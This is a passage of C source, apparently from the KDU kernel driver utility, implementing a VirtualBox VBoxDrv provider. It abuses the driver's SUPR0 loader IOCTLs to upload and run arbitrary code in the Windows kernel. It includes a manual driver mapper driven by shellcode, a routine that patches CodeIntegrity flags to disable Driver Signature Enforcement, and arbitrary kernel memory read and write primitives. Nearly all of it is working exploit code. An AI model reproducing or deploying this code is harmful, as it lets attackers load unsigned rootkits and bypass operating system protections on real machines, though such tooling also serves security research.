    Cookie->Hdr.rc = 0;
    Cookie->u.In.u32ReqVersion = 0;
    Cookie->u.In.u32MinVersion = 0;
    RtlCopyMemory(Cookie->u.In.szMagic, SUPCOOKIE_MAGIC, sizeof(SUPCOOKIE_MAGIC));

    if (!supCallDriver(DeviceHandle,
        SUP_IOCTL_COOKIE,
        Cookie,
        SUP_IOCTL_COOKIE_SIZE_IN,
        Cookie,
        SUP_IOCTL_COOKIE_SIZE_OUT))
    {
        supShowWin32Error("[!] SUP_IOCTL_COOKIE call failed", GetLastError());
        return FALSE;
    }

    if (Cookie->Hdr.rc == VERR_VERSION_MISMATCH) {

        uIOCVersion = Cookie->u.Out.u32DriverVersion;
        if (uIOCVersion == 0 || uIOCVersion == 0xffffffff) {
            supPrintfEvent(kduEventError,
                "[!] SUP_IOCTL_COOKIE handshake failed, driver reported invalid IOC version\r\n");
            return FALSE;
        }

        supPrintfEvent(kduEventInformation,
            "[+] Driver reports IOC version 0x%lX, retrying handshake\r\n",
            uIOCVersion);

        RtlSecureZeroMemory(Cookie, sizeof(SUPCOOKIE));
        Cookie->Hdr.u32Cookie = SUPCOOKIE_INITIAL_COOKIE;
        Cookie->Hdr.cbIn = SUP_IOCTL_COOKIE_SIZE_IN;
        Cookie->Hdr.cbOut = SUP_IOCTL_COOKIE_SIZE_OUT;
        Cookie->Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
        Cookie->Hdr.rc = 0;
        Cookie->u.In.u32ReqVersion = uIOCVersion;
        Cookie->u.In.u32MinVersion = uIOCVersion;
        RtlCopyMemory(Cookie->u.In.szMagic, SUPCOOKIE_MAGIC, sizeof(SUPCOOKIE_MAGIC));

        if (!supCallDriver(DeviceHandle,
            SUP_IOCTL_COOKIE,
            Cookie,
            SUP_IOCTL_COOKIE_SIZE_IN,
            Cookie,
            SUP_IOCTL_COOKIE_SIZE_OUT))
        {
            supShowWin32Error("[!] SUP_IOCTL_COOKIE call failed (retry)", GetLastError());
            return FALSE;
        }
    }

    if (Cookie->Hdr.rc != VINF_SUCCESS) {
        supPrintfEvent(kduEventError,
            "[!] SUP_IOCTL_COOKIE handshake failed, rc = 0x%lX\r\n",
            (ULONG)Cookie->Hdr.rc);
        return FALSE;
    }

    supPrintfEvent(kduEventInformation,
        "[+] Cookie handshake OK, driver IOC 0x%lX, session version 0x%lX\r\n",
        Cookie->u.Out.u32DriverVersion,
        Cookie->u.Out.u32SessionVersion);

    return TRUE;
}

/*
* VBoxpNegotiateInterface
*
* Purpose:
*
* SUP_IOCTL_COOKIE handshake plus SUPDRV_IOC version gate and wire form
* selection, shared by the mapper and the raw code execution path.
*
*/
BOOL VBoxpNegotiateInterface(
    _In_ HANDLE DeviceHandle,
    _Out_ PSUPCOOKIE Cookie
)
{
    if (!VBoxIssueCookie(DeviceHandle, Cookie))
        return FALSE;

    if (Cookie->u.Out.u32SessionVersion >= SUPDRV_IOC_VERSION_3_2) {

        supPrintfEvent(kduEventError,
            "[!] Driver is 3.2+ (IOC 0x%lX), B-form LDR_OPEN is not supported by this provider\r\n",
            Cookie->u.Out.u32SessionVersion);

        return FALSE;
    }

    if (Cookie->u.Out.u32SessionVersion >= SUPDRV_IOC_VERSION_3_0) {
        g_VBoxCtlLdrOpen = SUP_IOCTL_LDR_OPEN_30;
        g_VBoxCtlLdrLoad = SUP_IOCTL_LDR_LOAD_30;
        g_VBoxCtlLdrFree = SUP_IOCTL_LDR_FREE_30;
        g_VBoxCtlCallVMMR0 = SUP_IOCTL_CALL_VMMR0_30;
        g_VBoxWireForm30 = TRUE;
        supPrintfEvent(kduEventInformation,
            "[+] 3.0.x/3.1.x wire forms selected (LDR_OPEN f3, LDR_LOAD BIG4, LDR_FREE f5, CALL_VMMR0 f7)\r\n");
    }
    else {
        g_VBoxCtlLdrOpen = SUP_IOCTL_LDR_OPEN;
        g_VBoxCtlLdrLoad = SUP_IOCTL_LDR_LOAD;
        g_VBoxCtlLdrFree = SUP_IOCTL_LDR_FREE;
        g_VBoxCtlCallVMMR0 = SUP_IOCTL_CALL_VMMR0_20;
        g_VBoxWireForm30 = FALSE;
        supPrintfEvent(kduEventInformation,
            "[+] 1.6.x/2.x wire forms selected (LDR_OPEN f5, LDR_LOAD BIG6, LDR_FREE f7, CALL_VMMR0 f9)\r\n");
    }

    return TRUE;
}

/*
* VBoxpRunKernelImage
*
* Purpose:
*
* Complete SUPR0 loader lifecycle shared by all provider actions:
*
*   SUP_IOCTL_COOKIE      negotiate interface version, select wire forms
*   SUP_IOCTL_LDR_OPEN    allocate loader slot, query image base
*   SUP_IOCTL_LDR_LOAD    upload composite image (InitCode stub + code at 0x10)
*   SUP_IOCTL_CALL_VMMR0  trigger uploaded code, u64Arg = image base
*   SUP_IOCTL_LDR_FREE    release loader slot
*
* The InitCode stub is patched into the image after the wire forms are known,
* it moves u64Arg (the image base) into RCX and jumps to the code at
* VBOX_INITCODE_OFFSET.
*
* ReadyEventHandle selects the completion mode:
*
*   non-NULL : standard KDU shellcode mode, the shellcode continues its work
*              in a system thread, wait for the ready event before the slot
*              is released and report the payload result.
*   NULL     : raw code mode, the image code runs synchronously on the
*              CALL_VMMR0 caller thread, the slot is released as soon as the
*              request completes. The stubs used in this mode return
*              VINF_SUCCESS, so a non-success rc means the driver refused
*              the request before the code was called.
*
*/
BOOL VBoxpRunKernelImage(
    _In_opt_ PKDU_CONTEXT Context,
    _In_ HANDLE DeviceHandle,
    _In_ PVOID pvImage,
    _In_ ULONG cbImage,
    _In_opt_ HANDLE ReadyEventHandle,
    _In_opt_ HANDLE SectionHandle
)
{
    BOOL bSuccess = FALSE;
    BOOL bImageOpened = FALSE;
    RTR0PTR pvImageBase = NULL;

    SUPCOOKIE cookie;
    SUPLDROPEN openLdr;
    PSUPLDRLOAD pLoadTask = NULL;
    SUPCALLVMMR0 callVMMR0;
    SUPLDRFREE ldrFree;
    CHAR szImageName[32];
    SIZE_T memIO;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    RtlSecureZeroMemory(&cookie, sizeof(cookie));

    do {

        //
        // Negotiate interface version and select the wire forms.
        //
        if (!VBoxpNegotiateInterface(DeviceHandle, &cookie))
            break;

        //
        // Patch image InitCode stub for the negotiated entry point form.
        //
        if (g_VBoxWireForm30)
            RtlCopyMemory(pvImage, g_VBoxInitCode30, sizeof(g_VBoxInitCode30));
        else
            RtlCopyMemory(pvImage, g_VBoxInitCodeLegacy, sizeof(g_VBoxInitCodeLegacy));

        //
        // SUP_IOCTL_LDR_OPEN: allocate loader slot, query image base.
        //
        VBoxpBuildImageName(szImageName, RTL_NUMBER_OF(szImageName));

        RtlSecureZeroMemory(&openLdr, sizeof(openLdr));
        openLdr.Hdr.u32Cookie = cookie.u.Out.u32Cookie;
        openLdr.Hdr.u32SessionCookie = cookie.u.Out.u32SessionCookie;
        openLdr.Hdr.cbIn = SUP_IOCTL_LDR_OPEN_SIZE_IN;
        openLdr.Hdr.cbOut = SUP_IOCTL_LDR_OPEN_SIZE_OUT;
        openLdr.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
        openLdr.Hdr.rc = 0;
        openLdr.u.In.cbImage = cbImage;
        StringCchCopyA(openLdr.u.In.szName,
            RT_SIZEOFMEMB(SUPLDROPEN, u.In.szName),
            szImageName);

        if (!supCallDriver(DeviceHandle,
            g_VBoxCtlLdrOpen,
            &openLdr,
            SUP_IOCTL_LDR_OPEN_SIZE_IN,
            &openLdr,
            SUP_IOCTL_LDR_OPEN_SIZE_OUT))
        {
            supShowWin32Error("[!] SUP_IOCTL_LDR_OPEN call failed", GetLastError());
            break;
        }

        if (openLdr.Hdr.rc != VINF_SUCCESS) {
            supPrintfEvent(kduEventError,
                "[!] SUP_IOCTL_LDR_OPEN refused, rc = 0x%lX\r\n", (ULONG)openLdr.Hdr.rc);
            break;
        }

        bImageOpened = TRUE;
        pvImageBase = openLdr.u.Out.pvImageBase;

        supPrintfEvent(kduEventInformation,
            "[+] Loader slot opened, pvImageBase = 0x%llX, needs_loading = %lu\r\n",
            (ULONG64)pvImageBase,
            (ULONG)openLdr.u.Out.fNeedsLoading);

        //
        // SUP_IOCTL_LDR_LOAD: upload image, entry point = image base.
        //
        memIO = PAGE_SIZE + cbImage;
        pLoadTask = (PSUPLDRLOAD)supHeapAlloc(memIO);
        if (pLoadTask == NULL) {
            supPrintfEvent(kduEventError, "[!] Could not allocate LDR_LOAD request buffer\r\n");
            break;
        }

        RtlSecureZeroMemory(pLoadTask, memIO);
        pLoadTask->Hdr.u32Cookie = cookie.u.Out.u32Cookie;
        pLoadTask->Hdr.u32SessionCookie = cookie.u.Out.u32SessionCookie;
        pLoadTask->Hdr.cbIn = SUP_IOCTL_LDR_LOAD_SIZE_IN(cbImage);
        pLoadTask->Hdr.cbOut = SUP_IOCTL_LDR_LOAD_SIZE_OUT;
        pLoadTask->Hdr.fFlags = SUPREQHDR_FLAGS_MAGIC;
        pLoadTask->Hdr.rc = 0;
        pLoadTask->u.In.eEPType = SUPLDRLOADEP_VMMR0;
        pLoadTask->u.In.pvImageBase = pvImageBase;
        pLoadTask->u.In.EP.VMMR0.pvVMMR0 = VBOXDRV_FAKE_VMMR0;
        pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryEx = pvImageBase;
        pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryFast = pvImageBase;
        pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryInt = pvImageBase;
        pLoadTask->u.In.cbImage = cbImage;

        RtlCopyMemory(pLoadTask->u.In.achImage, pvImage, cbImage);

        if (!supCallDriver(DeviceHandle,
            g_VBoxCtlLdrLoad,
            pLoadTask,
            pLoadTask->Hdr.cbIn,
            pLoadTask,
            SUP_IOCTL_LDR_LOAD_SIZE_OUT))
        {
            supShowWin32Error("[!] SUP_IOCTL_LDR_LOAD call failed", GetLastError());
            break;
        }

        if (pLoadTask->Hdr.rc != VINF_SUCCESS) {
            supPrintfEvent(kduEventError,
                "[!] SUP_IOCTL_LDR_LOAD refused, rc = 0x%lX\r\n", (ULONG)pLoadTask->Hdr.rc);
            break;
        }

        supPrintfEvent(kduEventInformation,
            "[+] Image uploaded, mapped at 0x%llX, size = 0x%lX\r\n",
            (ULONG64)pvImageBase,
            cbImage);

        //
        // Trigger the image: SUP_IOCTL_CALL_VMMR0, METHOD_BUFFERED path.
        //
        RtlSecureZeroMemory(&callVMMR0, sizeof(callVMMR0));
        callVMMR0.Hdr.u32Cookie = cookie.u.Out.u32Cookie;
        callVMMR0.Hdr.u32SessionCookie = cookie.u.Out.u32SessionCookie;
        callVMMR0.Hdr.cbIn = SUP_IOCTL_CALL_VMMR0_SIZE_IN;
        callVMMR0.Hdr.cbOut = SUP_IOCTL_CALL_VMMR0_SIZE_OUT;
        callVMMR0.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
        callVMMR0.Hdr.rc = 0;

        if (g_VBoxWireForm30) {
            callVMMR0.u.In30.pVMR0 = (ULONG64)VBOXDRV_FAKE_VMMR0;
            callVMMR0.u.In30.idCpu = 0;
            callVMMR0.u.In30.uOperation = 0;
            callVMMR0.u.In30.u64Arg = (ULONG64)pvImageBase;
        }
        else {
            callVMMR0.u.In20.pVMR0 = (ULONG64)VBOXDRV_FAKE_VMMR0;
            callVMMR0.u.In20.uOperation = 0;
            callVMMR0.u.In20.u32Reserved = 0;
            callVMMR0.u.In20.u64Arg = (ULONG64)pvImageBase;
        }

        if (!supCallDriver(DeviceHandle,
            g_VBoxCtlCallVMMR0,
            &callVMMR0,
            SUP_IOCTL_CALL_VMMR0_SIZE_IN,
            &callVMMR0,
            SUP_IOCTL_CALL_VMMR0_SIZE_OUT))
        {
            supShowWin32Error("[!] SUP_IOCTL_CALL_VMMR0 call failed", GetLastError());
            break;
        }

        supPrintfEvent(kduEventInformation,
            "[+] SUP_IOCTL_CALL_VMMR0 issued, rc = 0x%lX\r\n",
            (ULONG)callVMMR0.Hdr.rc);

        if (ReadyEventHandle != NULL) {

            //
            // KDU shellcode mode: wait for the shellcode to trigger the event.
            //
            if (WaitForSingleObject(ReadyEventHandle, KDU_SHELLCODE_TIMEOUT_MS) != WAIT_OBJECT_0) {
                supPrintfEvent(kduEventError,
                    "[!] Shellcode did not trigger the event within %lu ms.\r\n",
                    (ULONG)KDU_SHELLCODE_TIMEOUT_MS);
                printf_s("[!] Payload result as left by the shellcode:\r\n");
            }
            else {
                bSuccess = TRUE;
            }

            if (Context != NULL && SectionHandle != NULL)
                KDUShowPayloadResult(Context, SectionHandle, bSuccess);

        }
        else {

            //
            // Raw code mode: the image code has been executed synchronously
            // on the caller thread by the time the request completes.
            //
            bSuccess = (callVMMR0.Hdr.rc == VINF_SUCCESS);

            if (!bSuccess) {
                supPrintfEvent(kduEventError,
                    "[!] SUP_IOCTL_CALL_VMMR0 refused, rc = 0x%lX\r\n",
                    (ULONG)callVMMR0.Hdr.rc);
            }
        }

    } while (FALSE);

    //
    // Free the uploaded image, the payload itself has been already mapped
    // by the shellcode into its own pool allocation.
    //
    if (bImageOpened) {

        RtlSecureZeroMemory(&ldrFree, sizeof(ldrFree));
        ldrFree.Hdr.u32Cookie = cookie.u.Out.u32Cookie;
        ldrFree.Hdr.u32SessionCookie = cookie.u.Out.u32SessionCookie;
        ldrFree.Hdr.cbIn = SUP_IOCTL_LDR_FREE_SIZE_IN;
        ldrFree.Hdr.cbOut = SUP_IOCTL_LDR_FREE_SIZE_OUT;
        ldrFree.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
        ldrFree.Hdr.rc = 0;
        ldrFree.u.In.pvImageBase = pvImageBase;

        if (supCallDriver(DeviceHandle,
            g_VBoxCtlLdrFree,
            &ldrFree,
            SUP_IOCTL_LDR_FREE_SIZE_IN,
            &ldrFree,
            SUP_IOCTL_LDR_FREE_SIZE_OUT))
        {
            if (ldrFree.Hdr.rc != VINF_SUCCESS) {
                supPrintfEvent(kduEventWarning,
                    "[~] SUP_IOCTL_LDR_FREE rc = 0x%lX\r\n", (ULONG)ldrFree.Hdr.rc);
            }
            else {
                supPrintfEvent(kduEventInformation,
                    "[+] Uploaded image freed\r\n");
            }
        }
        else {
            supShowWin32Error("[!] SUP_IOCTL_LDR_FREE call failed", GetLastError());
        }
    }

    if (pLoadTask)
        supHeapFree(pLoadTask);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bSuccess;
}

/*
* VBoxpExecuteKernelCode
*
* Purpose:
*
* Execute self-contained code in kernel mode through the VBoxDrv SUPR0
* loader.
*
*/
BOOL VBoxpExecuteKernelCode(
    _In_ HANDLE DeviceHandle,
    _In_ PVOID pvCode,
    _In_ ULONG cbCode
)
{
    BOOL bSuccess = FALSE;
    ULONG cbImage = VBOX_INITCODE_OFFSET + cbCode;
    PBYTE pvImage;

    if (cbImage < cbCode) {
        supPrintfEvent(kduEventError, "[!] Image size overflow\r\n");
        return FALSE;
    }

    pvImage = (PBYTE)supHeapAlloc(cbImage);
    if (pvImage) {

        RtlCopyMemory(pvImage + VBOX_INITCODE_OFFSET, pvCode, cbCode);

        bSuccess = VBoxpRunKernelImage(NULL,
            DeviceHandle,
            pvImage,
            cbImage,
            NULL,
            NULL);

        supHeapFree(pvImage);
    }
    else {
        supPrintfEvent(kduEventError, "[!] Could not allocate image buffer\r\n");
    }

    return bSuccess;
}

/*
* VBoxMapDriver
*
* Purpose:
*
* Run mapper: upload KDU shellcode V4 through the VBoxDrv SUPR0 loader
* interface and trigger it with SUP_IOCTL_CALL_VMMR0.
*
*/
BOOL VBoxMapDriver(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ImageBase
)
{
    BOOL bSuccess = FALSE;
    HANDLE sectionHandle = NULL;
    HANDLE readyEventHandle = NULL;
    PVOID pvShellCode = NULL;
    ULONG cbShellCode = 0;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    do {

        //
        // Build standard KDU shellcode (V4) with payload stored in shared section.
        //
        pvShellCode = KDUSetupShellCode(Context, ImageBase, &sectionHandle);
        if (pvShellCode == NULL) {
            supPrintfEvent(kduEventError, "[!] Error while building shellcode, abort\r\n");
            break;
        }

        cbShellCode = ScSizeOf(Context->ShellVersion, NULL);

        readyEventHandle = ScCreateReadyEvent(Context->ShellVersion, pvShellCode);
        if (readyEventHandle == NULL) {
            supPrintfEvent(kduEventError, "[!] Error building the ready event handle, abort\r\n");
            break;
        }

        bSuccess = VBoxpRunKernelImage(Context,
            Context->DeviceHandle,
            pvShellCode,
            cbShellCode,
            readyEventHandle,
            sectionHandle);

    } while (FALSE);

    if (pvShellCode)
        ScFree(pvShellCode, cbShellCode);

    if (readyEventHandle)
        CloseHandle(readyEventHandle);

    if (sectionHandle)
        NtClose(sectionHandle);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bSuccess;
}

/*
* VBoxControlDSE
*
* Purpose:
*
* Change Windows CodeIntegrity flags state via VBoxDrv.
*
*/
BOOL VBoxControlDSE(
    _In_ PKDU_CONTEXT Context,
    _In_ ULONG DSEValue,
    _In_ ULONG_PTR Address
)
{
    BOOL bResult = FALSE;
    BYTE shellBuffer[SHELLCODE_SMALL];
    SIZE_T shellSize = sizeof(g_VBoxDSEFixStub);

    FUNCTION_ENTER_MSG(__FUNCTION__);

    RtlFillMemory(shellBuffer, sizeof(shellBuffer), 0xCC);
    RtlCopyMemory(shellBuffer, g_VBoxDSEFixStub, shellSize);

    *(PULONG_PTR)&shellBuffer[VBOX_DSEFIX_ADDR_OFFSET] = Address;
    *(PULONG)&shellBuffer[VBOX_DSEFIX_VALUE_OFFSET] = DSEValue;

    printf_s("[+] DSE flags (0x%p) new value to be written: %lX\r\n",
        (PVOID)Address,
        DSEValue);

    bResult = VBoxpExecuteKernelCode(Context->DeviceHandle,
        shellBuffer,
        (ULONG)shellSize);

    if (bResult) {
        supPrintfEvent(kduEventInformation,
            "[+] DSE patch executed successfully\r\n");
    }

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bResult;
}

/*
* VBoxReadKernelVM
*
* Purpose:
*
* Read kernel virtual memory through the VBoxDrv SUPR0 loader primitive.
*
*/
_Success_(return != FALSE)
BOOL WINAPI VBoxReadKernelVM(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR Address,
    _Out_writes_bytes_(NumberOfBytes) PVOID Buffer,
    _In_ ULONG NumberOfBytes
)
{
    BOOL bResult = FALSE, bLocked = FALSE;
    ULONG stubSize;
    SIZE_T span = 0;
    ULONG_PTR pageBase = 0;
    BYTE stubBuffer[sizeof(g_VBoxReadStubSmap)];

    FUNCTION_ENTER_MSG(__FUNCTION__);

    do {

        if (Buffer == NULL || NumberOfBytes == 0) {
            supPrintfEvent(kduEventError, "[!] Invalid read parameters\r\n");
            break;
        }

        if (NumberOfBytes > VBOX_RW_MAX_BYTES) {
            supPrintfEvent(kduEventError,
                "[!] Read size 0x%lX exceeds limit 0x%lX\r\n",
                NumberOfBytes,
                (ULONG)VBOX_RW_MAX_BYTES);
            break;
        }

        //
        // SMAP capable CPUs require stac/clac around the user page access,
        // pre-SMAP CPUs would #UD on these instructions.
        //
        if (VBoxpIsSmapSupported()) {
            stubSize = (ULONG)sizeof(g_VBoxReadStubSmap);
            RtlCopyMemory(stubBuffer, g_VBoxReadStubSmap, stubSize);
        }
        else {
            stubSize = (ULONG)sizeof(g_VBoxReadStubPlain);
            RtlCopyMemory(stubBuffer, g_VBoxReadStubPlain, stubSize);
        }

        *(PULONG_PTR)&stubBuffer[VBOX_READ_SRC_OFFSET] = Address;
        *(PULONG_PTR)&stubBuffer[VBOX_READ_DST_OFFSET] = (ULONG_PTR)Buffer;
        *(PULONG_PTR)&stubBuffer[VBOX_READ_SIZE_OFFSET] = NumberOfBytes;

        //
        // Lock destination pages so they stay resident for the duration of
        // the kernel side copy, buffer is usually a caller stack variable.
        //
        pageBase = (ULONG_PTR)Buffer & ~(ULONG_PTR)(PAGE_SIZE - 1);
        span = (((ULONG_PTR)Buffer + NumberOfBytes) - pageBase + PAGE_SIZE - 1) & ~(SIZE_T)(PAGE_SIZE - 1);

        bLocked = supVirtualLock((PVOID)pageBase, span);
        if (!bLocked) {
            supPrintfEvent(kduEventWarning,
                "[~] supVirtualLock failed, gle = 0x%lX, continuing\r\n",
                GetLastError());
        }

        bResult = VBoxpExecuteKernelCode(DeviceHandle, stubBuffer, stubSize);

    } while (FALSE);

    if (bLocked)
       supVirtualUnlock((PVOID)pageBase, span);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bResult;
}

/*
* VBoxWriteKernelVM
*
* Purpose:
*
* Write kernel virtual memory through the VBoxDrv SUPR0 loader primitive.
*
*/
BOOL WINAPI VBoxWriteKernelVM(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR Address,
    _In_reads_bytes_(NumberOfBytes) PVOID Buffer,
    _In_ ULONG NumberOfBytes
)
{
    BOOL bResult = FALSE;
    ULONG cbCode = VBOX_WRITE_CODE_SIZE + NumberOfBytes;
    PBYTE pvCode = NULL;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    do {

        if (Buffer == NULL || NumberOfBytes == 0) {
            supPrintfEvent(kduEventError, "[!] Invalid write parameters\r\n");
            break;
        }

        if (NumberOfBytes > VBOX_RW_MAX_BYTES) {
            supPrintfEvent(kduEventError,
                "[!] Write size 0x%lX exceeds limit 0x%lX\r\n",
                NumberOfBytes,
                (ULONG)VBOX_RW_MAX_BYTES);
            break;
        }

        pvCode = (PBYTE)supHeapAlloc(cbCode);
        if (pvCode == NULL) {
            supPrintfEvent(kduEventError, "[!] Could not allocate write stub buffer\r\n");
            break;
        }

        RtlFillMemory(pvCode, cbCode, 0xCC);
        RtlCopyMemory(pvCode, g_VBoxWriteStub, VBOX_WRITE_CODE_SIZE);

        *(PULONG_PTR)&pvCode[VBOX_WRITE_DEST_OFFSET] = Address;
        *(PLONG)&pvCode[VBOX_WRITE_DISP_OFFSET] =
            (LONG)(VBOX_WRITE_CODE_SIZE - (VBOX_WRITE_DISP_OFFSET + 4));
        *(PULONG_PTR)&pvCode[VBOX_WRITE_SIZE_OFFSET] = NumberOfBytes;

        RtlCopyMemory(pvCode + VBOX_WRITE_CODE_SIZE, Buffer, NumberOfBytes);

        bResult = VBoxpExecuteKernelCode(DeviceHandle, pvCode, cbCode);

    } while (FALSE);

    if (pvCode)
        supHeapFree(pvCode);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bResult;
}
